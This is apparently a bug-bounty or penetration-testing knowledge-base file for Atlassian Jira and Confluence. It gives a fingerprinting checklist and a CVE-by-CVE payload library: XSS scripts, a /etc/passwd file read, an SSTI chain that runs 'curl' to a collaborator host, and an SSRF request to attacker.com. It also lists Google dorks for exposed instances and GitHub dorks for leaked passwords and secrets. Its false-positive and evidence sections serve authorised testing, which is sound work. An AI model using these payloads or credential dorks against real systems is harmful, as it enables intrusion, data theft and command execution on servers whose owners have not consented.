# Atlassian Jira / Confluence — vuln-class knowledge base

> Distilled 2026-11-09 from skills2 corpus + writeups corpus. Reference material only —
> NOT a confirmed finding. Promote any specific instance through the normal Exploitability
> Gate (AGENTS.md §10) before reporting.

## Attacker Model

Jira and Confluence are both long-lived Java monoliths with a large historic CVE surface, heavy
plugin ecosystems, and admin/API endpoints that frequently leak information or accept
unauthenticated requests even on current versions. Treat any in-scope Atlassian instance as
"check version first, then run the full CVE sweep for that version" rather than guessing — most
of the impactful bugs here are documented, numbered CVEs with known PoC paths, not novel logic.

## Testing Checklist

1. Fingerprint + version: `/dologin.action` (Confluence), `/rest/api/content`,
   `MicrosoftSharePointTeamServices`-equivalent headers aren't relevant here — use
   `X-Confluence-Request-Time` header and `/secure/Dashboard.jspa` (Jira) banner/footer.
2. Run the version-matched CVE list below (SSRF/XSS/RCE/info-disclosure) — do not skip the
   unauthenticated `mypermissions` check, it is free and fast.
3. Google-dork recon for exposed dashboards, filters, and user pickers before touching the app
   directly.
4. GitHub org-dork for leaked Jira/Confluence/Atlassian credentials.
5. Check `/rest/tinymce/1/macro/preview` (Confluence) for SSTI/file-read via the `_template`
   parameter.

## Technique / Payload Library

**Unauthenticated privilege check (do this on every Jira instance, zero risk):**
```
GET /rest/api/2/mypermissions
GET /rest/api/3/mypermissions
curl https://jira.target/rest/api/2/mypermissions | jq | grep -iB6 '"havePermission": true'
```
Any `true` for an unauthenticated caller, or any unexpected `true` for a low-priv authenticated
user, is a vulnerability.

**Jira CVE sweep (test each against the fingerprinted version):**
```
CVE-2017-9506 (SSRF)        /plugins/servlet/oauth/users/icon-url?consumerUri=<ssrf>
CVE-2018-20824 (XSS)        /plugins/servlet/Wallboard/?dashboardId=10000&dashboardId=10000&cyclePeriod=alert(document.domain)
CVE-2019-8451 (SSRF)        /plugins/servlet/gadgets/makeRequest?url=https://<host>:1337@example.com
CVE-2019-8449 (info disc)   /rest/api/latest/groupuserpicker?query=1&maxResults=50000&showAvatar=true
CVE-2019-8442 (info disc)   /s/<anything>/_/META-INF/maven/com.atlassian.jira/atlassian-jira-webapp/pom.xml
CVE-2019-3403 (user enum)   /rest/api/2/user/picker?query=<username>   (valid vs invalid response differs)
CVE-2019-3402 (XSS)         /secure/ConfigurePortalPages!default.jspa?view=search&searchOwnerUserName=<script>alert(1)</script>&Search=Search
CVE-2019-3396 (path trav/RCE) POST /rest/tinymce/1/macro/preview {"contentId":"...","macro":{"name":"widget","body":"","params":{"url":"https://viddler.com/v/x","width":"1000","height":"1000","_template":"file:///etc/passwd"}}}
CVE-2019-11581 (SSTI)       /secure/ContactAdministrators!default.jspa -- subject/body: $i18n.getClass().forName('java.lang.Runtime').getMethod('getRuntime',null).invoke(null,null).exec('curl http://COLLABORATOR').waitFor()
CVE-2020-14179 (info disc)  /secure/QueryComponent!Default.jspa
CVE-2020-14178 (project enum) /browse.<project_key>  (valid vs invalid error differs; sometimes unauth project access)
CVE-2020-14181 (user enum)  /secure/ViewUserHover.jspa?username=<username>
CVE-2020-36287 (dashboard leak) /rest/dashboards/1.0/10000/gadget/{ID}/prefs  (anonymous dashboards leak private info via gadgets)
CVE-2020-36289 (unauth user enum) /secure/QueryComponentRendererValue!Default.jspa?assignee=user:admin  (Jira <8.5.13 / <8.13.5 / <8.15.1)
CVE-2022-0540 (auth bypass) see github.com/Pear1y/CVE-2022-0540-RCE
CVE-2022-26135 (full-read SSRF, Mobile Plugin, authenticated) POST /rest/nativemobile/1.0/batch {"requests":[{"method":"GET","location":"@attacker.com"}]}
CVE-2021-26086 (file read, Jira Server/DC 8.4.0) /_/;/WEB-INF/web.xml , /_/;/META-INF/maven/.../pom.xml , URL-encoded ;  variants (/_/%3B/...)
CVE-2018-5230 (XSS)         /issues/?filter=-8 -> "Updated Range:" field, single-quote payload only (15-char limit on one field, unlimited on "In range")
CVE-2020-29453 (pre-auth file read) /s/<token>/_/%2e/META-INF/maven/com.atlassian.jira/atlassian-jira-webapp/pom.xml
```
Scanner tools: `jLoot` (netspooky), `Jiraffe` (0x48piraj — covers CVE-2017-9506/2019-8449/
2019-11581/2019-8451 together), `jira_scan` (bcoles), `Jira-Lens` (MayankPandey01).

**Jira Google dorks:**
```
inurl:/plugins/servlet/wallboard/                          (dashboards, XSS-vulnerable CVE-2018-20824)
inurl:"/ConfigurePortalPages!default.jspa?view=popular"    (exposed dashboards)
inurl:/ManageFilters.jspa?filterView=popular AND (intext:All users OR intext:Shared with the public OR intext:Public)  (exposed filters)
inurl:/UserPickerBrowser.jspa -intitle:Login -intitle:Log  (exposed user list)
inurl:"dashboard.jspa"
intext:"Welcome to JIRA" "Powered by a free Atlassian Jira community"
inurl:/ContactAdministrators!default.jspa
inurl:/secure/attachment/ filetype:log OR filetype:txt
```

**GitHub recon dorks (Jira/Confluence/Atlassian/Okta secrets):**
```
"site.com" send_keys
"site.com" client_secret
"site.com" jira/root password
"org:target" pwd/pass/passwd/password
"target. atlassian" pwd/pass/passwd/password
"target. okta" pwd/pass/passwd/password
"Jira. target" pwd/pass/passwd/password
```

**Confluence (via Jira ecosystem — cross-ref `enriched-security-skills/confluence`):**
```
CVE-2021-26084 (Webwork OGNL injection, RCE)   github.com/march0s1as/CVE-2021-26084
/rest/tinymce/1/macro/preview — same SSTI/file-read sink as Jira's CVE-2019-3396
/s/<rand>/_/;/WEB-INF/web.xml — historic traversal to read WEB-INF config
/rest/api/content — content enumeration, macro-preview RCE surface
/plugins/servlet/oauth/view-consumer-info — OAuth consumer secret leakage
intext:"Confluence" ext:jsp intitle:"Jira"
inurl:http://confluence.*/login.action
allinurl: /confluence/login.action?
intitle:dashboard-confluence
```

## Known False-Positive Patterns

- A version-matched CVE PoC that returns the generic login page instead of the documented
  response means the endpoint is patched or gated — don't claim the CVE without the actual
  documented differential (error-message content, timing, or response body).
- User-enumeration CVEs (differential valid/invalid response) require showing BOTH responses
  side by side — a single response screenshot is not evidence.
- `mypermissions` returning an empty permission set for an anonymous caller is the *expected*
  secure baseline, not a finding.

## Evidence Requirements

- CVE-matched findings: raw request/response showing the documented vulnerable behavior, plus
  the exact version string from fingerprinting.
- SSTI (CVE-2019-11581): outbound Collaborator/interactsh hit confirming command execution, not
  just a 200 response.
- Dashboard/user-enum leaks: the specific private data disclosed (redacted in the report).

## Related Writeups

- `writeups/processed/cross-site-scripting-xss-how-i-converted-ssrf-to-xss-in-a-ssrf-vulnerable-jira.md`
  (index #232, devanshbatham-awesome-bugbounty-writeups) — SSRF-to-XSS conversion in a
  SSRF-vulnerable Jira instance, directly related to the CVE-2017-9506/CVE-2019-8451 SSRF class
  above.

## Sources

skills2 `Jire Vulnerability/jire.md`, `enriched-security-skills/confluence/SKILL.md`; writeups/index.md #232.
